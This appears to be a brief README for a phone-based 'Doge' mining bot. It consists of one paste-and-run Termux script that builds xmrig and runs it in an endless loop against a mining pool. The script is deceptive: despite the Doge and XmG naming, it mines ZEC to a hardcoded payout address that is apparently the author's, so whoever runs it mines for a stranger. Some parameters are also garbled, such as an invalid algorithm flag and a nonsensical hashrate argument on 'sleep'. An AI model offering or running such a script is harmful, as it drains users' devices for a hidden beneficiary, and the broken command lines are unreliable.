# Mining-XmG-Doge-coin
Boot mining tercepat Tanpa ribet 
cat << 'EOF' > ~/zcash.sh
#!/data/data/com.termux/files/usr/bin/bash
for p in "$(command -v xmrig)" "$HOME/xmrig/build/xmrig" "$HOME/.unmineable/bin/xmrig"; do [ -x "$p" ] && XMRIG="$p" && break; done
if [ -z "$XMRIG" ]; then
  pkg update -y && pkg install -y git cmake clang make libuv openssl
  rm -rf "$HOME/xmrig" && git clone --depth 1 https://github.com/xmrig/xmrig.git "$HOME/xmrig"
  mkdir -p "$HOME/xmrig/build" && cd "$HOME/xmrig/build" || exit 1
  cmake .. -DWITH_HWLOC=ON -DWITH_HTTPD=ON -DWITH_OPENCL=ON -DWITH_CUDA=ON
  make -j1
  XMRIG="$HOME/xmrig/build/xmrig"
fi
termux-wake-lock
while true; do
  "$XMRIG" -o stratum+tcp://rx.unmineable.com:3333 -a rx/10000 -k -u ZEC:t1VoWpt2sRzztZxh5s7fmKGKCZLhwuVzRJ9.HP1 -p x --randomx-mode=light --threads=2 --print-time=2 
  sleep 1 --Hashrate=900.987KH/s
done
EOF
chmod +x ~/zcash.sh && bash ~/zcash.sh
